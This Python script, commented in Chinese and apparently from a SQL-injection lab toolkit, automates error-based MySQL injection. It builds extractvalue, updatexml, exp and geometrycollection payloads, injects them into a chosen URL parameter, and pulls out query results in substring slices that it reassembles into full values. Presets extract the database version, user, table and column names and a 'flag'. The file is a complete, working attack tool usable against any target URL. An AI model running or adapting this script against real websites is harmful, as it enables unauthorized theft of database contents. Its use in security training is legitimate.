#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
报错注入取数据 —— 确定函数后，一段段把数据抠出来
------------------------------------------------------------------
报错函数的返回值长度有限制（extractvalue 只能吐 32 字符左右），
所以取长内容要配合 substr 分段：第 1~30 字、再 31~60 字……
本脚本自动切段拼回完整内容。
"""
import argparse, re, urllib.parse

TEMPLATES = {
    "extractvalue": "extractvalue(1,concat(0x7e,({sub})))",
    "updatexml":    "updatexml(1,concat(0x7e,({sub})),1)",
    "exp":          "exp(~(select * from(select {sub})a))",
    "geometrycollection": "geometrycollection((select * from(select {sub})a))",
}
FUNCS_ORDER = ["extractvalue", "updatexml", "exp", "geometrycollection"]

PICK = {
    "extractvalue": r"~([^~'<\n]*)",
    "updatexml":    r"~([^~'<\n]*)",
    "exp":          r"~([^~'<\n]*)",
    "geometrycollection": r"~([^~'<\n]*)",
}

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " AND " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

PRESETS = {
    "version":  "(SELECT version())",
    "database": "(SELECT database())",
    "user":     "(SELECT user())",
    "tables":   "(SELECT group_concat(table_name) FROM information_schema.tables"
                " WHERE table_schema=database())",
    "columns":  "(SELECT group_concat(column_name) FROM information_schema.columns"
                " WHERE table_schema=database())",
    "flag":     "(SELECT flag FROM users LIMIT 1)",
}


def main():
    ap = argparse.ArgumentParser(
        description="报错注入取数据：分段把任意 SQL 结果搬出来，自动拼回完整内容。",
        epilog="例：python 03_error/err_extract.py --url \"http://lab/vuln/err?id=1\" --param id --sql \"(SELECT flag FROM users LIMIT 1)\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--func", default="auto", choices=["auto"] + list(TEMPLATES),
                    help="用哪个报错函数；默认 auto 自动挑能用的那个")
    ap.add_argument("--what", default="version",
                    choices=["version", "database", "user", "tables", "columns", "flag"],
                    help="想取什么（不用写 SQL）：版本 / 库名 / 用户 / 表清单 / 字段清单 / flag")
    ap.add_argument("--sql", default="",
                    help="高级：自定义子查询，填了就以它为准（一般不用填）")
    ap.add_argument("--slice", type=int, default=30, help="每段字符数，默认 30（extractvalue 上限约 32）")
    ap.add_argument("--max", type=int, default=600, help="最多取多少字符，默认 600，防止死循环")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()
    if not a.sql:
        a.sql = PRESETS[a.what]

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    sql = a.sql.strip()
    if not sql.startswith("("):
        sql = "(" + sql + ")"
    info("目标 %s" % a.url)
    info("取值语句 %s" % sql)

    def fetch(func):
        tpl, pat = TEMPLATES[func], PICK[func]
        out, pos = [], 0
        while pos < a.max:
            sub = "substr(%s,%d,%d)" % (sql, pos + 1, a.slice)
            pl = tpl.format(sub=sub)
            r = http(build(a.url, key, orig, pl, a.comment, a.quote), headers=hd, timeout=a.timeout)
            v = find_in(r.text or "", pat)
            if v is None:
                return None, out
            if not v:
                break
            out.append(v)
            print("  %s %3d  %s" % (DIM, pos + 1, v + RESET))
            if len(v) < a.slice:
                break
            pos += a.slice
        return "".join(out), out

    funcs = FUNCS_ORDER if a.func == "auto" else [a.func]
    full, out, used = "", [], None
    for f in funcs:
        if len(funcs) > 1:
            info("试 %s ..." % f)
        val, parts = fetch(f)
        if val:
            full, out, used = val, parts, f
            break
    if used is None:
        if a.func == "auto":
            bad("四个函数都没取到值。先跑 err_payload.py 确认报错有没有被模板吞掉")
        else:
            bad("%s 没取到值，换 --func auto 或先跑 err_payload.py" % a.func)
        sys.exit(1)
    a.func = used
    if len(funcs) > 1:
        ok("用的是 %s" % used)
    if a.json:
        json_out({"url": a.url, "sql": sql, "func": a.func, "value": full, "parts": out})
        return
    print()
    ok("完整内容（%d 字符）：" % len(full))
    print()
    print("    " + full)

if __name__ == "__main__":
    main()
